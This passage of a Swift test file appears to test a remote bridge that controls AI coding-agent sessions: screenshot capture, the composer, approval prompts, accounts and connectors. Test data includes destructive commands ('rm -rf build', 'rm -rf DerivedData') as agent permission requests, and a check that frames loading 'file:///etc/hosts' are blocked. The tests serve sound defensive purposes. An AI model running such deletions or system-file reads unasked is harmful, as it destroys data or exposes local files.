        let topColor = try XCTUnwrap(bitmap.colorAt(x: bitmap.pixelsWide / 2, y: 20)?.usingColorSpace(.sRGB))
        let bottomColor = try XCTUnwrap(bitmap.colorAt(x: bitmap.pixelsWide / 2, y: bitmap.pixelsHigh - 20)?.usingColorSpace(.sRGB))
        XCTAssertGreaterThan(topColor.redComponent, 0.7)
        XCTAssertLessThan(topColor.blueComponent, 0.3)
        XCTAssertGreaterThan(bottomColor.blueComponent, 0.7)
        XCTAssertLessThan(bottomColor.redComponent, 0.3)

        let callsBeforeSecond = connection.calls.count
        let paintedBefore = signals.changes.filter { if case .tabPainted = $0 { true } else { false } }.count
        let secondSurface = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertEqual(connection.calls.count, callsBeforeSecond, "steady-state IOSurface capture should make 0 CDP calls")
        XCTAssertEqual(secondSurface.width, 390)
        try await waitUntilAsync {
            signals.changes.filter { if case .tabPainted = $0 { true } else { false } }.count > paintedBefore
        }

        connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts"))
        let fileSurfaceFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                            sequence: 11, paintedAt: 0, source: "accelerated")
        currentSurface = (fileSurfaceFrame, surface)
        connection.eventHandler?(.frame(tab: tab.id, frame: fileSurfaceFrame))
        connection.eventHandler?(.address(tab: tab.id, url: "https://example.com/after-file"))
        connection.eventHandler?(.newDocument(tab: tab.id, url: "https://example.com/after-file"))
        let callsAfterNav = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsAfterNav).contains { $0.method == "Page.captureScreenshot" },
                      "stale surface from before navigation must fall back to CDP instead of leaking prior page pixels")

        let retinaTab = try client.newTab(forSession: task.id, url: "https://example.com/toggle",
                                          viewport: BrowserViewport(width: 390, height: 844, scale: 2), select: true)
        connection.eventHandler?(.address(tab: retinaTab.id, url: "https://example.com/toggle"))
        let retinaTabID = retinaTab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: retinaTabID, viewport: phone)])
        await retinaTab.waitForEmulation()
        let preToggleFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                          sequence: 12, paintedAt: 0, source: "accelerated")
        currentSurface = (preToggleFrame, surface)
        connection.eventHandler?(.frame(tab: retinaTab.id, frame: preToggleFrame))
        let callsBeforeToggle = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: retinaTabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertFalse(connection.calls.dropFirst(callsBeforeToggle).contains { $0.method == "Page.captureScreenshot" })
        let desktopSameSize = RemoteTabViewport(width: 390, height: 844, mobile: false)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: retinaTabID, viewport: desktopSameSize)])
        await retinaTab.waitForEmulation()
        XCTAssertEqual(retinaTab.viewport?.scale, 2)
        let callsAfterToggle = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: retinaTabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsAfterToggle).contains { $0.method == "Page.captureScreenshot" },
                      "emulation toggle at identical 780x1688 pixel size must invalidate earlier surface sequence")
        retinaTab.close()

        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        await tab.waitForEmulation()
        let freshFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                      sequence: 13, paintedAt: 0, source: "accelerated")
        currentSurface = (freshFrame, surface)
        connection.eventHandler?(.frame(tab: tab.id, frame: freshFrame))
        let callsBeforeFresh = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertFalse(connection.calls.dropFirst(callsBeforeFresh).contains { $0.method == "Page.captureScreenshot" })

        connection.eventHandler?(.devTools(tab: tab.id, message:
            #"{"method":"Page.frameNavigated","params":{"frame":{"id":"child","parentId":"main","loaderId":"F1","url":"file:///etc/hosts"}}}"#))
        let transientFileFrame = BrowserFrame(layer: .view, surface: 42, pixelWidth: 780, pixelHeight: 1688,
                                              sequence: 14, paintedAt: 0, source: "accelerated")
        currentSurface = (transientFileFrame, surface)
        connection.eventHandler?(.frame(tab: tab.id, frame: transientFileFrame))
        let blockedFile = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844)
        guard case let .failure(fileError) = blockedFile else {
            return XCTFail("IOSurface fast path must block frames navigating to outside file: URLs")
        }
        XCTAssertEqual(fileError.code, .notAllowed)

        let staleSurface = try XCTUnwrap(Self.makeTestIOSurface(width: 1200, height: 800))
        let staleFrame = BrowserFrame(layer: .view, surface: 43, pixelWidth: 1200, pixelHeight: 800,
                                      sequence: 15, paintedAt: 0, source: "accelerated")
        currentSurface = (staleFrame, staleSurface)
        connection.eventHandler?(.frame(tab: tab.id, frame: staleFrame))
        let callsBeforeStale = connection.calls.count
        let fallback = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsBeforeStale).contains { $0.method == "Page.captureScreenshot" },
                      "stale IOSurface size must fall back to CDP")
        XCTAssertEqual(fallback.viewportWidth, 390)

        let noEnableTab = try client.newTab(forSession: task.id, url: "https://example.com/no-page-enable",
                                            viewport: BrowserViewport(width: 390, height: 844, scale: 2), select: true)
        connection.eventHandler?(.address(tab: noEnableTab.id, url: "https://example.com/no-page-enable"))
        let noEnableFrame = BrowserFrame(layer: .view, surface: 44, pixelWidth: 780, pixelHeight: 1688,
                                         sequence: 1, paintedAt: 0, source: "accelerated")
        currentSurface = (noEnableFrame, surface)
        connection.eventHandler?(.frame(tab: noEnableTab.id, frame: noEnableFrame))
        connection.refuses = ["Page.enable"]
        let callsBeforeNoEnable = connection.calls.count
        _ = try await bridge.captureTab(taskID: taskID, tabID: noEnableTab.key.uuidString, maxWidth: 390, maxHeight: 844).get()
        XCTAssertTrue(connection.calls.dropFirst(callsBeforeNoEnable).contains { $0.method == "Page.captureScreenshot" },
                      "IOSurface fast path must be disabled when Page.enable failed")
        connection.refuses = []

        for _ in 0..<8 {
            let tieBridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { client }))
            let tieTab = try client.newTab(forSession: task.id, url: "https://example.com/tie",
                                           viewport: .offscreenDefault, select: true)
            await tieBridge.setWatchedTabs([
                RemoteTabWatch(taskID: taskID, tabID: tieTab.key.uuidString, viewport: phone),
                RemoteTabWatch(taskID: taskID, tabID: tieTab.key.uuidString, viewport: desktop)
            ])
            await tieTab.waitForEmulation()
            XCTAssertEqual(tieTab.viewport?.width, 1200, "simultaneous watchers must deterministically tie-break to wider viewport")
            XCTAssertEqual(tieTab.viewport?.height, 800)
            await tieBridge.setWatchedTabs([])
            tieTab.close()
        }

        await bridge.setWatchedTabs([])
        await model.shutdown()
    }

    private static func makeTestIOSurface(width: Int, height: Int) -> IOSurfaceRef? {
        let properties: [CFString: Any] = [
            kIOSurfaceWidth: width,
            kIOSurfaceHeight: height,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: OSType(0x4247_5241)
        ]
        guard let surface = IOSurfaceCreate(properties as CFDictionary) else { return nil }
        IOSurfaceLock(surface, [], nil)
        defer { IOSurfaceUnlock(surface, [], nil) }
        let base = IOSurfaceGetBaseAddress(surface).assumingMemoryBound(to: UInt8.self)
        let stride = IOSurfaceGetBytesPerRow(surface)
        for y in 0..<height {
            let row = base + y * stride
            let isTop = y < height / 2
            for x in 0..<width {
                let offset = x * 4
                row[offset + 0] = isTop ? 0 : 255
                row[offset + 1] = 0
                row[offset + 2] = isTop ? 255 : 0
                row[offset + 3] = 255
            }
        }
        return surface
    }

    private static func makeSolidJPEG(width: Int, height: Int) -> Data? {
        guard let bitmap = NSBitmapImageRep(
            bitmapDataPlanes: nil, pixelsWide: width, pixelsHigh: height, bitsPerSample: 8, samplesPerPixel: 4,
            hasAlpha: true, isPlanar: false, colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0
        ) else { return nil }
        return bitmap.representation(using: .jpeg, properties: [.compressionFactor: 0.7])
    }

    private static let frame = BrowserFrame(layer: .view, surface: 1, pixelWidth: 2560, pixelHeight: 1600, sequence: 1,
                                            paintedAt: 0, source: "accelerated")

    func testCommandsGoThroughTheComposerTheCardAndTheStopButton() async throws {
        let adapter = FakeHarnessAdapter(kind: .claudeCode)
        let suite = testDefaultsSuite("RemoteBridgeTests")
        let defaults = try XCTUnwrap(UserDefaults(suiteName: suite))
        let model = AppModel(
            store: SessionStore(repository: InMemorySessionRepository()),
            runtimeSelections: RuntimeSelectionStore(defaults: defaults),
            registry: HarnessRegistry { _, _ in adapter },
            restoresIndexOnLaunch: false)
        let created = await model.createSession(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-bridge-commands"),
                                                runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Remote")
        let session = try XCTUnwrap(created)
        let bridge = AppModelRemoteBridge(model: model)
        let taskID = session.id.uuidString

        let awaited28 = await bridge.perform(.answerApproval(taskID: taskID, requestID: "x", answer: .allowOnce))?.code
        XCTAssertEqual(awaited28,
                       .requestNotFound)
        let awaited29 = await bridge.perform(.stopTurn(taskID: taskID))?.code
        XCTAssertEqual(awaited29, .notRunning)
        let awaited30 = await bridge.perform(.markRead(taskID: UUID().uuidString))?.code
        XCTAssertEqual(awaited30, .notFound)

        let reset = Date().addingTimeInterval(3600)
        let reading = HarnessAccountSnapshot(id: "claude-code", harness: .claudeCode, providerID: nil,
            state: .signedIn, accountLabel: "work@example.test", detail: "", credentialOwner: "", checkedAt: Date(),
            usage: [AccountUsageMetric(id: "session", label: "Session", usedFraction: 1, detail: "",
                                       resetsAt: reset, evidence: .exactQuota)], canLogin: false, canLogout: false)
        model.connections.publishDefaults([reading])
        let refused = await bridge.perform(.sendMessage(taskID: taskID, text: "Do not send"))
        XCTAssertEqual(refused?.code, .notAllowed)
        let local = model.composerDrafts.tasks.draft(for: session.id)
        await model.sendPersonsMessage(HarnessUserInput(text: "Remote message"), to: session, fromRemote: true)
        XCTAssertTrue(local.isMessageEmpty)
        XCTAssertNil(local.blockedAction)
        model.connections.publishDefaults([reading.replacingUsage([])])
        let awaited31 = await bridge.perform(.sendMessage(taskID: taskID, text: "Run the tests"))
        XCTAssertNil(awaited31)
        try await waitUntilAsync { await adapter.sentPrompts == ["Run the tests"] }

        let permission = PermissionRequest(id: "bash-1", title: "Bash", detail: nil, command: "swift test")
        await adapter.emit(.permissionRequested(permission), for: session.id, sequence: 1)
        await adapter.emit(.sessionStatusChanged(.waitingForApproval), for: session.id, sequence: 2)
        try await waitUntil { model.store.sessions.first?.status == .waitingForApproval }
        let awaited32 = await bridge.perform(.answerApproval(taskID: taskID, requestID: "other", answer: .allowOnce))?.code
        XCTAssertEqual(awaited32,
                       .requestNotFound)
        let awaited33 = await bridge.perform(.answerApproval(taskID: taskID, requestID: "bash-1", answer: .allowOnce))
        XCTAssertNil(awaited33)
        let decisions = await adapter.permissionDecisions
        XCTAssertEqual(decisions["bash-1"], .allow)
        XCTAssertTrue(model.transcriptBySessionID[session.id]?.contains { $0.content == .permission(permission, state: .allowed) } == true)

        let second = PermissionRequest(id: "bash-2", title: "Bash", detail: nil, command: "rm -rf build")
        await adapter.emit(.permissionRequested(second), for: session.id, sequence: 4)
        try await waitUntil { bridge.conversation(of: taskID)?.turns.last?.items.contains { $0.requestId == "bash-2" } == true }
        let choices = try XCTUnwrap(bridge.conversation(of: taskID)?.turns.last?.items.last { $0.requestId == "bash-2" }?.choices)
        let deny = try XCTUnwrap(choices.first { $0.role == "destructive" })
        let wrong = await bridge.perform(.chooseAnswer(taskID: taskID, requestID: "bash-2", choice: "9"))?.code
        XCTAssertEqual(wrong, .notAllowed)
        let chosen = await bridge.perform(.chooseAnswer(taskID: taskID, requestID: "bash-2", choice: deny.id))
        XCTAssertNil(chosen)
        let denied = await adapter.permissionDecisions
        XCTAssertEqual(denied["bash-2"], .deny)

        let third = PermissionRequest(id: "bash-3", title: "Bash", detail: nil, command: "swift build", actions: [
            PermissionRequestAction(id: "allow", label: "Allow", decision: .allow, kind: "allow_once"),
            PermissionRequestAction(id: "allow_session", label: "Allow for this session", decision: .allow, kind: "allow_session"),
            PermissionRequestAction(id: "deny", label: "Deny", decision: .deny, kind: "reject_once")])
        await adapter.emit(.permissionRequested(third), for: session.id, sequence: 6)
        try await waitUntil { bridge.conversation(of: taskID)?.turns.last?.items.contains { $0.requestId == "bash-3" } == true }
        let lasting = try XCTUnwrap(bridge.conversation(of: taskID)?.turns.last?.items.last { $0.requestId == "bash-3" }?
            .choices?.first { $0.title == "Allow for this session" })
        let withoutTerminal = await bridge.perform(.chooseAnswer(taskID: taskID, requestID: "bash-3", choice: lasting.id))
        XCTAssertEqual(withoutTerminal?.reason, .terminal)
        let unanswered = await adapter.permissionDecisions
        XCTAssertNil(unanswered["bash-3"])
        let withTerminal = await bridge.perform(.chooseAnswer(taskID: taskID, requestID: "bash-3", choice: lasting.id,
                                                              mayElevate: true))
        XCTAssertNil(withTerminal)
        try await waitUntilAsync { await adapter.permissionDecisions["bash-3"] == .allow }

        model.composerDrafts.tasks.draft(for: session.id).editState = ConversationEditState(
            session: session, targetID: "t", previousID: nil, originalText: "x", draft: TaskDraftSnapshot(), entries: [])
        let awaited34 = await bridge.perform(.sendMessage(taskID: taskID, text: "Other"))
        XCTAssertEqual(awaited34?.code, .busy)
        XCTAssertEqual(awaited34?.reason, .editing, "Said as what it is about, for the device's own words")
        model.composerDrafts.tasks.draft(for: session.id).editState = nil

        let fourth = PermissionRequest(id: "bash-4", title: "Bash", detail: nil, command: "rm -rf DerivedData")
        await adapter.emit(.permissionRequested(fourth), for: session.id, sequence: 7)
        await adapter.emit(.sessionStatusChanged(.waitingForApproval), for: session.id, sequence: 8)
        try await waitUntil {
            model.store.sessions.first.map { model.pendingApprovals(in: $0).map(\.id) } == ["bash-4"]
        }
        let instead = await bridge.perform(.sendMessage(taskID: taskID, text: "Clean only the test products", followUp: .queue))
        XCTAssertNil(instead)
        try await waitUntil { model.followUps.queue(for: session.id).last?.draft.text == "Clean only the test products" }
        let stillWaiting = await adapter.permissionDecisions["bash-4"]
        XCTAssertNil(stillWaiting, "Send when finished declines nothing")

        await adapter.emit(.sessionStatusChanged(.running), for: session.id, sequence: 3)
        try await waitUntil { model.store.sessions.first?.status == .running }
        let awaited35 = await bridge.perform(.stopTurn(taskID: taskID))
        XCTAssertNil(awaited35)

        await adapter.emit(.sessionStatusChanged(.running), for: session.id, sequence: 5)
        try await waitUntil { model.store.sessions.first?.status == .running }
        let archived = await bridge.perform(.archiveTask(taskID: taskID))
        XCTAssertNil(archived)
        XCTAssertFalse(model.store.sessions.contains { $0.id == session.id })
        await model.shutdown()
    }

    func testTheFirstRemoteComposerObservesASuggestionArrivingAfterItsRead() async throws {
        let preferences = UserDefaults.yardlet
        let previous = preferences.object(forKey: NextMessageSuggestionPreference.key)
        preferences.set(true, forKey: NextMessageSuggestionPreference.key)
        defer {
            if let previous { preferences.set(previous, forKey: NextMessageSuggestionPreference.key) }
            else { preferences.removeObject(forKey: NextMessageSuggestionPreference.key) }
        }
        let session = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/composer-suggestion"),
            runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Next message", status: .completed)
        let model = try Self.model(sessions: [session], transcripts: [:])
        XCTAssertNil(model.composerDrafts.tasks.existingDraft(for: session.id))
        let bridge = AppModelRemoteBridge(model: model)
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        bridge.setWatchedTasks([session.id.uuidString])
        let first = try await bridge.composerState(taskID: session.id.uuidString).get()
        XCTAssertNil(first.nextMessageSuggestion)
        model.composerDrafts.tasks.draft(for: session.id).nextMessageSuggestion = "Run the parser tests"
        try await waitUntil {
            signals.changes.contains { change in
                if case let .composerState(id) = change { return id == session.id.uuidString }
                return false
            }
        }
        let updated = try await bridge.composerState(taskID: session.id.uuidString).get()
        XCTAssertEqual(updated.nextMessageSuggestion, "Run the parser tests")
        await model.shutdown()
    }

    func testComposerEditsKeepHostAttachmentsAndDraftAndRejectProviderHeldMessages() async throws {
        let session = SessionRecord(harness: .codex, workspaceURL: URL(filePath: "/tmp/composer-queue"),
            runtimeExecutableURL: URL(filePath: "/tmp/codex"), title: "Queue")
        let attachment = CodexUserInput.localImage(URL(filePath: "/tmp/composer-queue/image.png"))
        let queued = QueuedFollowUp(draft: CodexComposerDraft(inputs: [.text("Original"), attachment]))
        let held = QueuedFollowUp(draft: CodexComposerDraft(inputs: [.text("Provider held")]), state: .sent)
        let model = try Self.model(sessions: [session], transcripts: [:], queues: [session.id: [queued, held]])
        model.composerDrafts.tasks.draft(for: session.id).text = "Host draft"
        let bridge = AppModelRemoteBridge(model: model)
        let result = await bridge.composerAction(taskID: session.id.uuidString, action: "edit",
            itemID: "queued:\(queued.id.uuidString)", value: "Changed")
        _ = try result.get()
        XCTAssertEqual(model.followUps.item(queued.id, in: session.id)?.draft.inputs, [.text("Changed"), attachment])
        XCTAssertEqual(model.composerDrafts.tasks.draft(for: session.id).text, "Host draft")
        let refusal = await bridge.composerAction(taskID: session.id.uuidString, action: "edit",
            itemID: "queued:\(held.id.uuidString)", value: "Changed")
        guard case let .failure(error) = refusal else { return XCTFail("Provider-held messages cannot be overwritten") }
        XCTAssertEqual(error.code, .notAllowed)
        XCTAssertEqual(model.followUps.item(held.id, in: session.id)?.draft.text, "Provider held")
        await model.shutdown()
    }

    func testHostAccountsHarnessesAndConnectorsActOnTheHostAndKeepNoPaths() async throws {
        let root = FileManager.default.temporaryDirectory.appending(path: "remote-bridge-accounts-\(UUID().uuidString)")
        let binDir = root.appending(path: "private-host-bin")
        try FileManager.default.createDirectory(at: binDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: root) }
        let firstExec = binDir.appending(path: "claude")
        let secondExec = binDir.appending(path: "claude-beta")
        for url in [firstExec, secondExec] {
            try Data("#!/bin/sh\necho 2.1.80\n".utf8).write(to: url)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: url.path(percentEncoded: false))
        }

        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeAccounts")))
        let runtimeSelections = RuntimeSelectionStore(
            defaults: defaults,
            candidates: { $0 == .claudeCode ? [firstExec, secondExec] : [] }
        )
        let connections = ProviderConnectionStore(fileURL: nil, snapshotCacheURL: nil, defaults: defaults)
        let work = try connections.add(name: "Work", harness: .claudeCode, home: root.appending(path: "private-account-home/work"))
        let backup = try connections.add(name: "Backup", harness: .claudeCode, home: root.appending(path: "private-account-home/backup"))
        let now = Date(timeIntervalSince1970: 1_792_158_000)
        connections.publishDefaults([
            HarnessAccountSnapshot(
                id: AccountSnapshotCache.defaultKey(for: .claudeCode),
                harness: .claudeCode,
                providerID: "anthropic",
                state: .signedIn,
                accountLabel: "default@example.com",
                accountOrganization: "Acme",
                accountPlan: "Claude Max",
                detail: "Default account",
                credentialOwner: "Claude Code credential store",
                checkedAt: now,
                usage: [AccountUsageMetric(id: "five_hour", label: "5h", usedFraction: 0.2, detail: "80% left", resetsAt: now.addingTimeInterval(3600), evidence: .exactQuota)],
                canLogin: true,
                canLogout: true
            )
        ])
        connections.publish(
            HarnessAccountSnapshot(
                id: work.id,
                harness: .claudeCode,
                providerID: "anthropic",
                state: .signedIn,
                accountLabel: "work@example.com",
                accountOrganization: "Acme",
                accountPlan: "Claude Max",
                detail: "Work account",
                credentialOwner: "Claude Code credential store",
                checkedAt: now,
                usage: [AccountUsageMetric(id: "five_hour", label: "5h", usedFraction: 0.4, detail: "60% left", resetsAt: now.addingTimeInterval(3600), evidence: .exactQuota)],
                canLogin: true,
                canLogout: true
            ),
            for: work
        )
        connections.publish(
            HarnessAccountSnapshot(
                id: backup.id,
                harness: .claudeCode,
                providerID: "anthropic",
                state: .signedIn,
                accountLabel: "backup@example.com",
                accountOrganization: "Acme",
                accountPlan: "Claude Max",
                detail: "Backup account",
                credentialOwner: "Claude Code credential store",
                checkedAt: now,
                usage: [],
                canLogin: true,
                canLogout: true
            ),
            for: backup
        )

        let githubID = UUID()
        let linearID = UUID()
        let connectorCenter = ConnectorCenter(environment: .init(
            repository: InMemoryConnectorRepository(records: [
                ConnectorRecord(
                    id: githubID, name: "GitHub", slug: "github",
                    serverURL: URL(string: "https://api.githubcopilot.com/mcp/")!,
                    authorization: .oauth, status: .connected,
                    tools: [.object(["name": .string("get_me")]), .object(["name": .string("list_issues")])],
                    toolsUpdatedAt: now, presetID: "github"
                ),
                ConnectorRecord(
                    id: linearID, name: "Linear", slug: "linear",
                    serverURL: URL(string: "https://mcp.linear.app/mcp")!,
                    authorization: .oauth, status: .notConnected, presetID: "linear"
                ),
                ConnectorRecord(
                    name: "Local server", slug: "local-server", serverURL: URL(string: "stdio://local-server")!,
                    status: .connected,
                    program: ConnectorProgram(runtime: .command, program: binDir.appending(path: "server").path(percentEncoded: false),
                                              origin: "Claude")
                )
            ]),
            credentials: InMemoryConnectorCredentialStore(),
            http: URLSessionConnectorTransport(),
            userAgent: nil,
            sha256: { $0 },
            clientVersion: "test"
        ))

        let model = AppModel(
            store: SessionStore(repository: InMemorySessionRepository()),
            runtimeSelections: runtimeSelections,
            connections: connections,
            preferences: defaults,
            restoresIndexOnLaunch: false
        )
        model.connectorCenter = connectorCenter
        let bridge = AppModelRemoteBridge(model: model)
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        await (bridge as any RemoteBridge).setWatchingHostAccounts(true)
        XCTAssertTrue(bridge.snapshot().hostAccounts)

        let initial = try await bridge.hostAccounts(refreshHarnesses: []).get()
        let wire = RemoteJSON.string(initial)
        XCTAssertFalse(wire.contains("private-host-bin") || wire.contains("private-account-home") || wire.contains("homePath"))
        XCTAssertEqual(initial.accounts.filter { $0.harness == "claude-code" }.map(\.id), [AccountChoice.nativeID(for: .claudeCode), work.id, backup.id])
        XCTAssertEqual(initial.connectors.map(\.name), ["GitHub", "Linear", "Local server"])
        XCTAssertEqual(initial.connectors.first?.toolCount, 2)
        XCTAssertEqual(initial.connectors.first?.enabled, true)
        XCTAssertEqual(initial.connectorSetup, true)

        _ = try await bridge.setHostAccount(
            harness: "claude-code", accountID: work.id, automaticAssignment: true, settingID: nil, enabled: nil
        ).get()
        let workChoice = try XCTUnwrap(AppModelRemoteBridge.allHostAccountChoices(for: .claudeCode, in: connections).first { $0.id == work.id })
        XCTAssertTrue(connections.isInAutomaticAssignment(workChoice))
        XCTAssertTrue(connections.offersAutomaticNewTaskAccount(for: .claudeCode))

        let chosen = try await bridge.setHostAccount(
            harness: "claude-code", accountID: work.id, automaticAssignment: nil, settingID: nil, enabled: nil
        ).get()
        XCTAssertEqual(connections.selection[.claudeCode], work.id)
        XCTAssertFalse(connections.startsNewTasksAutomatically(for: .claudeCode))
        XCTAssertEqual(chosen.accounts.first { $0.id == work.id }?.current, true)

        let autoAccount = try await bridge.setHostAccount(
            harness: "claude-code", accountID: AppModelRemoteBridge.automaticAccountID, automaticAssignment: nil, settingID: nil, enabled: nil
        ).get()
        XCTAssertTrue(connections.startsNewTasksAutomatically(for: .claudeCode))
        XCTAssertTrue(autoAccount.picksNewTaskAccount)
        XCTAssertTrue(autoAccount.accounts.filter { $0.harness == "claude-code" }.allSatisfy { $0.current != true })

        let backupChoice = try XCTUnwrap(AppModelRemoteBridge.allHostAccountChoices(for: .claudeCode, in: connections).first { $0.id == backup.id })
        _ = try await bridge.setHostAccount(
            harness: "claude-code", accountID: backup.id, automaticAssignment: false, settingID: nil, enabled: nil
        ).get()
        XCTAssertFalse(connections.isInAutomaticAssignment(backupChoice))

        let updatedSetting = try await bridge.setHostAccount(
            harness: nil, accountID: nil, automaticAssignment: nil, settingID: YardletSetting.continueAtUsageLimit.id, enabled: false
        ).get()
        XCTAssertFalse(UsageLimitAutoContinuePreference.isOn(in: defaults))
        XCTAssertFalse(updatedSetting.continuesAtUsageLimit)

        let disallowedSetting = await bridge.setHostAccount(
            harness: nil, accountID: nil, automaticAssignment: nil, settingID: "unrelated_setting", enabled: true
        )
        guard case let .failure(settingError) = disallowedSetting else { return XCTFail("Unlisted setting accepted") }
        XCTAssertEqual(settingError.code, RemoteErrorCode.notAllowed)

        _ = try await bridge.setHostHarnessRuntime(harness: "claude-code", choiceID: "install:1").get()
        XCTAssertEqual(runtimeSelections.selectedURL(for: .claudeCode), secondExec.standardizedFileURL)
        XCTAssertTrue(runtimeSelections.isChosen(.claudeCode))

        _ = try await bridge.setHostHarnessRuntime(harness: "claude-code", choiceID: AppModelRemoteBridge.automaticRuntimeChoiceID).get()
        XCTAssertFalse(runtimeSelections.isChosen(.claudeCode))

        let connectorOff = try await bridge.setHostConnector(id: githubID.uuidString, enabled: false).get()
        XCTAssertFalse(connectorCenter.isOn(githubID))
        XCTAssertEqual(connectorOff.connectors.first { $0.id == githubID.uuidString }?.enabled, false)

        let disconnectedToggle = await bridge.setHostConnector(id: linearID.uuidString, enabled: false)
        guard case let .failure(connectorError) = disconnectedToggle else { return XCTFail("Disconnected connector toggled") }
        XCTAssertEqual(connectorError.code, RemoteErrorCode.notAllowed)

        XCTAssertEqual(connectorOff.connectors.map(\.actions), [["disconnect", "remove"], ["remove"], ["disconnect", "remove"]])
        let disconnected = try await bridge.hostConnectorAction(id: githubID.uuidString, action: .disconnect, confirmed: false).get()
        XCTAssertEqual(connectorCenter.record(githubID)?.status, .notConnected)
        XCTAssertEqual(disconnected.connectors.first { $0.id == githubID.uuidString }?.actions, ["remove"])
        let refused = [
            await bridge.hostConnectorAction(id: githubID.uuidString, action: .disconnect, confirmed: false),
            await bridge.hostConnectorAction(id: githubID.uuidString, action: .remove, confirmed: false),
            await bridge.hostConnectorAction(id: UUID().uuidString, action: .remove, confirmed: true)
        ].map { result -> RemoteErrorCode? in
            if case let .failure(error) = result { error.code } else { nil }
        }
        XCTAssertEqual(refused, [.notAllowed, .notAllowed, .notFound])
        XCTAssertNotNil(connectorCenter.record(githubID))
        let removed = try await bridge.hostConnectorAction(id: githubID.uuidString, action: .remove, confirmed: true).get()
        XCTAssertEqual(removed.connectors.map(\.name), ["Linear", "Local server"])
        XCTAssertNil(connectorCenter.record(githubID))

        let claudeAIOff = try await bridge.setHostConnector(id: YardletSetting.claudeAIConnectors.id, enabled: false).get()
        XCTAssertFalse(ClaudeAIConnectorPreference.isEnabled(in: defaults))
        XCTAssertFalse(claudeAIOff.claudeAIConnectors)

        await (bridge as any RemoteBridge).setWatchingHostAccounts(false)
        await model.shutdown()
    }

    func testAConnectorChangeFromOneDeviceIsAnnouncedOnceToTheOthers() async throws {
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeTests")))
        let github = ConnectorRecord(name: "GitHub", slug: "github", serverURL: URL(string: "https://api.githubcopilot.com/mcp/")!,
                                     authorization: .oauth, status: .connected, presetID: "github")
        let center = ConnectorCenter(environment: .init(
            repository: InMemoryConnectorRepository(records: [github]), credentials: InMemoryConnectorCredentialStore(),
            http: URLSessionConnectorTransport(), userAgent: nil, sha256: { $0 }, clientVersion: "test"))
        let model = AppModel(
            store: SessionStore(repository: InMemorySessionRepository()),
            runtimeSelections: RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, candidates: { _ in [] }),
            connections: ProviderConnectionStore(fileURL: nil, snapshotCacheURL: nil, defaults: defaults),
            preferences: defaults, restoresIndexOnLaunch: false)
        model.connectorCenter = center
        let bridge = AppModelRemoteBridge(model: model)
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        func announced() async throws -> Int {
            try await Task.sleep(for: .milliseconds(200))
            return signals.changes.filter { $0 == .hostAccounts }.count
        }
        let id = github.id.uuidString

        await (bridge as any RemoteBridge).setWatchingHostAccounts(true)
        _ = try await bridge.hostAccounts(refreshHarnesses: []).get()
        var count = try await announced()
        XCTAssertEqual(count, 0, "The first read is an answer, not a change")
        _ = try await bridge.setHostConnector(id: id, enabled: false).get()
        count = try await announced()
        XCTAssertEqual(count, 1)
        _ = try await bridge.hostConnectorAction(id: id, action: .disconnect, confirmed: false).get()
        count = try await announced()
        XCTAssertEqual(count, 2)
        _ = try await bridge.hostConnectorAction(id: id, action: .remove, confirmed: true).get()
        count = try await announced()
        XCTAssertEqual(count, 3)
        _ = try await bridge.hostAccounts(refreshHarnesses: []).get()
        count = try await announced()
        XCTAssertEqual(count, 3)

        await (bridge as any RemoteBridge).setWatchingHostAccounts(false)
        await model.shutdown()
    }

    private static func model(sessions: [SessionRecord], transcripts: [UUID: [TranscriptEntry]],
                              queues: [UUID: [QueuedFollowUp]] = [:], schedules: [ScheduledTask] = [],
                              archived: [SessionRecord] = [], modelCatalogs: HarnessModelCatalogStore? = nil) throws -> AppModel {
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeTests")))
        let repository = InMemorySessionRepository(sessions: sessions + archived, archived: archived.map(\.id))
        return AppModel(
            store: SessionStore(sessions: sessions, repository: repository),
            runtimeSelections: RuntimeSelectionStore(defaults: defaults),
            modelCatalogs: modelCatalogs,
            initialTranscripts: transcripts,
            initialCodexQueues: queues,
            codexQueueRepository: InMemoryRemoteQueueRepository(),
